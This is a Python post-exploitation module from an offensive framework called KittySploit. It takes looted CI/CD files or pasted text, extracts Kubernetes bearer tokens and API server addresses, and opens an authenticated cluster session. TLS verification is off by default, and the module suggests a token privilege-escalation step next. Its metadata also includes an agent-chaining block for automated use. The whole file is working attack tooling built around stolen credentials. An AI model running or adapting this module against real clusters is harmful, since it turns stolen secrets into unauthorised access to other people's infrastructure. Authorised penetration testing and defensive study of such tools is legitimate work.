#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Spawn Kubernetes API session from CI/CD loot or inline kube token."""

from __future__ import annotations

import json
from pathlib import Path

from kittysploit import *
from core.framework.base_module import ModuleResult
from lib.protocols.kubernetes.kube_token_bridge import KubeLootTokenBridge


class Module(Post):
    __info__ = {
        "name": "Spawn Kubernetes session from loot",
        "description": "Extract bearer/JWT from loot and open listeners/container/kubernetes_api",
        "author": "KittySploit Team",
        "session_type": SessionType.KUBERNETES,
        "tags": ["kubernetes", "loot", "cicd", "chain"],
        "agent": {
            "approval_required": True,
            "chain": {
                "suggested_followups": ["post/kubernetes/analyze/token_privesc"],
            },
        },
    }

    session_id = OptString("", "Unused", False, advanced=True)
    target = OptString("", "API host or URL", True)
    api_server = OptString("", "Full API server URL override", False)
    token = OptString("", "Bearer token override", False)
    loot_path = OptString("", "Loot file path", False)
    inline_text = OptString("", "YAML/text with token", False)
    namespace = OptString("default", "Namespace", False)
    insecure = OptBool(True, "TLS insecure", False)

    def __init__(self, framework=None):
        super().__init__(framework)
        self.kubernetes_session_id = ""

    def run(self):
        bridge = KubeLootTokenBridge()
        blobs: list[str] = []
        inline = str(self.inline_text or "").strip()
        if inline:
            blobs.append(inline)
        loot = str(self.loot_path or "").strip()
        api_p = tok_p = ""
        if loot:
            path = Path(self.output_dir_path(loot)) if hasattr(self, "output_dir_path") else Path(loot)
            if not path.is_file() and self.framework:
                path = Path(getattr(self.framework, "output_dir", ".")) / loot.lstrip("/")
            payload = bridge.read_loot_file(path)
            if isinstance(payload, str):
                blobs.append(payload)
            elif payload is not None:
                blobs.append(json.dumps(payload))
                api_p, tok_p = bridge.parse_loot(payload)

        api = str(self.api_server or "").strip() or api_p
        tok = str(self.token or "").strip() or tok_p
        for blob in blobs:
            if not tok:
                tks = bridge.extract_tokens(blob)
                if tks:
                    tok = tks[0]
            if not api:
                api = bridge.extract_api_server(blob, default_host=str(self.target or ""))

        if not api:
            host = str(self.target or "").strip()
            if host:
                api = host if "://" in host else f"https://{host}:6443"

        if not api or not tok:
            print_error("Could not resolve api_server and token")
            return False

        sid = bridge.spawn_kubernetes_session(
            self.framework,
            api_server=api,
            token=tok,
            namespace=str(self.namespace or "default"),
            insecure=bool(self.insecure),
        )
        if not sid:
            return False
        self.kubernetes_session_id = sid
        print_success(f"Kubernetes session {sid}")
        return ModuleResult(success=True, session_id=sid)